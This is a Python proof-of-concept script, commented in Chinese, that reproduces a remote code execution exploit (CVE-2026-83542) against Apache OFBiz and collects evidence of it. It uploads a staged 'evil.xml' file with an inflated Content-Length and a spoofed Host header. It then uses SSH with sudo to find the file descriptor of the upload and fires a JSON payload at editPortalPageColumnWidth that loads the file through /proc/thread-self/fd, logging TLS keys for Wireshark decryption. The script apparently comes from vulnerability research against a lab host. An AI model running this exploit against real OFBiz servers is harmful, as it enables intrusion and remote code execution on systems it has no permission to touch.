#!/usr/bin/env python3
# 证据采集版：完整跑一遍攻击（暂存 + 载体命中），TLS 会话密钥写入 NSS keylog，
# 配合 pcap 可在 Wireshark 中解密出 editPortalPageColumnWidth 明文
import sys, os, time, ssl, http.client, html
sys.stdout.reconfigure(encoding="utf-8", errors="replace")
import paramiko

HOST, PORT = "192.168.70.132", 8443
KEYLOG = os.path.join(os.getcwd(), "tlskeys.log")
MARK = "CVE-2026-83542-RCE-OUTPUT"

ctx = ssl._create_unverified_context()
ctx.keylog_filename = KEYLOG   # NSS key log format

# --- 1. staging upload (与 exploit.py 相同结构) ---
XML = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "manual", "evil.xml"), "rb").read()
boundary = "----manualpoc83542"
head = ("--" + boundary + "\r\n"
        'Content-Disposition: form-data; name="uploadFile"; filename="evil.txt"\r\n'
        "Content-Type: text/xml\r\n\r\n").encode()
declared = len(head) + len(XML) + 4096 + 8000000
up = http.client.HTTPSConnection(HOST, PORT, context=ctx, timeout=90)
up.putrequest("POST", "/sfa/control/main", skip_host=True)
up.putheader("Host", f"127.0.0.1:{PORT}")
up.putheader("Content-Type", "multipart/form-data; boundary=" + boundary)
up.putheader("Content-Length", str(declared))
up.endheaders()
up.send(head); up.send(XML); up.send(b"\n" * 4096)
print("[*] staged", flush=True)

# --- 2. 等落盘 + SSH 查 fd（走 22 端口，不在 8443 抓包范围内） ---
time.sleep(15)
cli = paramiko.SSHClient(); cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
cli.connect(HOST, username="ubuntu", password="ubuntu", timeout=15)
cmd = ("J=$(pgrep -f 'org.apache.ofbiz' | head -1); "
       "echo ubuntu | sudo -S -p '' ls -l /proc/$J/fd 2>/dev/null "
       "| grep -oE '[0-9]+ -> /home/ubuntu/ofbiz/runtime/tmp/upload_[^ ]+' | tail -1")
_, so, _ = cli.exec_command(cmd, timeout=30)
line = so.read().decode().strip()
cli.close()
fd = line.split(" ")[0]
print("[*] staged fd =", fd, flush=True)

# --- 3. 载体包（同一 keylog 上下文），直到命中 ---
for n in range(1, 6):
    try:
        c = http.client.HTTPSConnection(HOST, PORT, context=ctx, timeout=40)
        body = ('{"mainDecoratorLocation":"file:/proc/thread-self/fd/' + fd + '"}').encode()
        c.putrequest("POST", "/sfa/control/editPortalPageColumnWidth", skip_host=True)
        c.putheader("Host", f"127.0.0.1:{PORT}")
        c.putheader("Content-Type", "application/json")
        c.putheader("Content-Length", str(len(body)))
        c.endheaders(body)
        r = c.getresponse()
        text = r.read().decode("utf-8", "replace")
        i = text.find(MARK)
        print(f"[*] hit try {n}: HTTP {r.status} marker={i>=0}", flush=True)
        if i >= 0:
            j = text.find("<", i)
            print("[+] output:", html.unescape(text[i:j]), flush=True)
            open(os.path.join(os.getcwd(), "rce_response_evidence.html"), "w", encoding="utf-8").write(text)
            break
        c.close()
    except Exception as e:
        print("try", n, type(e).__name__, e, flush=True)
    time.sleep(8)
print("[*] done. keylog:", KEYLOG, os.path.getsize(KEYLOG), "bytes", flush=True)
